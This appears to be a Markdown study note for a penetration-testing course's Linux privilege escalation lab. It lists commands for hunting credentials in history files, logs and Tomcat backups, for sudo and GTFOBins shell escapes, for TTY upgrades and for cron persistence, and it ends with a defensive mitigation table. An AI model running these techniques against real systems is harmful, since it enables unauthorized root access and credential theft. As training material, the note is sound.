```markdown
---
tags:
  - cpts
  - penetration-testing
  - linux-privilege-escalation
date: "2023-10-15"
status: complete
difficulty: intermediate
---

# Skills Assessment - Practical Exercises

> **🎯 Objective:** Master Linux privilege escalation through practical scenarios.

---

## 📋 Overview

This skills assessment covers comprehensive Linux privilege escalation methodology through five practical scenarios demonstrating key techniques: hidden file discovery, credential hunting, group privilege abuse, Tomcat exploitation, and sudo misconfiguration abuse.

**Key Concepts:**
- Hidden File Discovery
- Credential Hunting
- Group Privilege Abuse
- Web Service Exploitation
- Sudo Misconfiguration

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Connect to target system
ssh htb-student@TARGET_IP

# Basic situational awareness
whoami
id
hostname
uname -a
```

### Service-Specific Enumeration
```bash
# List hidden files and directories with details
ls -lA

# Look for configuration directories
ls -lA .config/

# Search for hidden files containing flags or sensitive data
find . -name ".*" -type f -exec ls -la {} \; 2>/dev/null
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Hidden configuration files with sensitive information | Initial access and lateral movement | High |
| Credentials in bash history files | User account compromise and lateral movement | Medium |
| ADM group membership providing elevated access to system resources | System file access and privilege escalation | High |
| Weak authentication on internal web services | Remote code execution with service account privileges | Critical |
| Misconfigured sudo permissions for system utilities | Direct root privilege escalation | Critical |

### Misconfiguration Checklist
- [ ] Hidden configuration files containing sensitive information
- [ ] Credentials in bash history files
- [ ] ADM group membership providing elevated access to system resources
- [ ] Weak authentication on internal web services
- [ ] Misconfigured sudo permissions for system utilities

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Hidden File Discovery
```bash
# List hidden files and directories with details
ls -lA

# Look for configuration directories
ls -lA .config/

# Search for hidden files containing flags or sensitive data
find . -name ".*" -type f -exec ls -la {} \; 2>/dev/null
```

### Attack Vector 2: Credential Hunting in Command History
```bash
# Check current user's history
cat ~/.bash_history

# Investigate other users' history files
cat /home/*/bash_history 2>/dev/null

# Search for passwords in history files
grep -i "password\|pass\|pwd\|secret" /home/*/.bash_history 2>/dev/null

# Look for SSH commands with passwords
grep -i "ssh.*pass" /home/*/.bash_history 2>/dev/null

# Search for database connections
grep -i "mysql.*-p" /home/*/.bash_history 2>/dev/null
```

### Attack Vector 3: Group Privilege Exploitation
```bash
# Check current user's group memberships
id
groups

# Analyze group privileges
getent group adm
getent group disk
getent group docker
getent group lxd

# ADM group provides access to log files
ls -la /var/log/

# Read system logs for sensitive information
find /var/log -readable 2>/dev/null

# Search logs for passwords or credentials
grep -r "password\|secret" /var/log/ 2>/dev/null
```

### Attack Vector 4: Web Application Service Exploitation
```bash
# Enumerate listening ports
netstat -tulpn | grep LISTEN
ss -tulpn

# Check for web services
curl -I http://localhost:8080
curl -I http://localhost:80

# Hunt for Tomcat configuration files
find /etc -name "*tomcat*" -type f 2>/dev/null
find /etc -name "*tomcat*" -type d 2>/dev/null

# Search for backup configuration files
ls -la /etc/tomcat9/
cat /etc/tomcat9/*.bak

# Extract credentials from configuration
grep -i "password\|user" /etc/tomcat9/tomcat-users.xml.bak
```

### Attack Vector 5: Sudo Misconfiguration Exploitation
```bash
# Check sudo privileges
sudo -l

# Look for NOPASSWD entries
sudo -l | grep "NOPASSWD"

# Identify allowed commands
sudo -l | grep -E "\(root\)"

# For busctl sudo permissions
sudo busctl --show-machine
# In busctl pager prompt:
!/bin/bash

# Other common GTFOBins exploits:
# vim: sudo vim -c ':!/bin/bash'
# nano: Ctrl+R Ctrl+X -> reset; bash 1>&0 2>&0  
# find: sudo find . -exec /bin/bash \; -quit
# less: sudo less /etc/passwd -> !/bin/bash

# Upgrade dumb shell to interactive TTY
python3 -c 'import pty;pty.spawn("/bin/bash")'

# Alternative upgrade methods
script /dev/null
stty raw -echo; fg; reset; export SHELL=/bin/bash; export TERM=screen
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Upgrade dumb shell to interactive TTY
python3 -c 'import pty;pty.spawn("/bin/bash")'

# Alternative upgrade methods
script /dev/null
stty raw -echo; fg; reset; export SHELL=/bin/bash; export TERM=screen

# Flag retrieval
cat /path/to/flag
```

### Persistence & Lateral Movement
```bash
# Maintain access through cron jobs or service files
crontab -e
systemctl edit --full <service>.service
```

---

## 🗺️ Exam Mental Model

```text
Systematic Enumeration -> Credential Discovery -> Group Privilege Abuse -> Web Service Exploitation -> Sudo Misconfiguration
```

> [!SUCCESS] Linux Privilege Escalation Rule of Thumb
> Always start with hidden file discovery and credential hunting before moving to more advanced techniques.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Hidden File Discovery | Regularly scan for unauthorized files in sensitive directories | Implement strict file permissions and monitoring |
| Credential Hunting | Monitor command history logs for suspicious activity | Use password managers and avoid storing credentials in scripts or history files |
| Group Privilege Abuse | Audit group memberships regularly | Restrict access to critical groups like ADM, disk, docker, lxd |
| Web Service Exploitation | Implement strong authentication mechanisms on internal services | Regularly update and patch web applications |
| Sudo Misconfiguration | Review sudo configurations for unnecessary permissions | Use the `sudoers` file to restrict command execution |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Hidden files often contain sensitive information that can provide initial access.
> 2. Command history files are a common source of credentials and should be monitored closely.
> 3. Group memberships like ADM, disk, docker, lxd provide elevated access to system resources.
> 4. Internal web services with weak authentication can lead to remote code execution.
> 5. Misconfigured sudo permissions can grant direct root privileges.

---

## 🔗 Related Topics

- [[linux-hidden-files]]
- [[bash-history-analysis]]
- [[group-membership-exploitation]]
- [[tomcat-manager-exploit]]
- [[sudo-misconfiguration]]

---

## 🧪 Practice

- [ ] HTB Room: `hidden`
- [ ] CTF Challenge: `flag-hunter`
- [ ] Reproduce exploit manually without tools
```